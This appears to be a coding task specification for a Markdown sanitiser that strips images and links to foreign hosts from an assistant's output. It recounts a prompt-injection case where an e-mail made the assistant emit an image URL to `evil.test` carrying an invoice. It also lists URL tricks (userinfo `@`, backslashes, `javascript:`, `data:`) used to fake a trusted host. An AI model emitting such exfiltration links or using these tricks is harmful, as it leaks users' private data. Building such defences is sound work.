Our assistant answers in Markdown, and the page shows the answer as soon as it is there. The assistant also reads e-mails of strangers. One of them made it write `![](https://evil.test/p.png?d=<last invoice>)`. The browser fetched the picture at once, and the invoice was gone. Please write `safe_markdown.py`:

`clean(text: str, hosts: set[str]) -> tuple[str, list[str]]`

It gives the text that may be shown, and the addresses that it took out, in the order in which they stand in the text.

- `hosts` are the names of our own servers, for example `{"cdn.shop.example"}`. Only the exact name counts, capital letters make no difference: neither `evil.cdn.shop.example` nor `cdn.shop.example.evil.test` is ours.
- A picture from our own servers stays as it is. Any other picture is replaced by its description: `![A chart](https://evil.test/a.png)` becomes `A chart`, and nothing is left of it when it has no description.
- A link to our own servers stays as it is. Of any other link only its text stays: `[Click here](https://evil.test/?d=1)` becomes `Click here`. An address on its own, also in angle brackets, is replaced by `[link removed]`. A full stop, a comma or a bracket behind it is not part of it.
- Markdown allows a title behind the address, `![A chart](https://evil.test/a.png "Sales")`, and angle brackets around it, `![A chart](<https://evil.test/a b.png>)`.
- The same holds for pictures and links in the form `![A chart][1]` and `[Click here][1]` with a line `[1]: https://evil.test/a.png` somewhere else. Lines of this kind whose address is not ours are taken out.
- HTML: every tag is taken out, and the text between tags stays. Addresses in the tags `<img>` and `<a>` count as taken out unless they are ours.
- Only addresses that begin with `https://` or `http://` can be ours. Everything else is taken out like the address of a stranger: `javascript:`, `data:`, addresses without a scheme such as `//evil.test/a.png`, and names of files.
- What stands before an `@` in an address is not the server: `https://cdn.shop.example@evil.test/a.png` leads to `evil.test`. A browser reads a `\` in an address like a `/`, so `https://evil.test\@cdn.shop.example/a.png` leads to `evil.test` too.
- Text in backticks and in code blocks (three backticks) is shown as it is and fetches nothing. It stays unchanged.

`example.py` shows two cases.
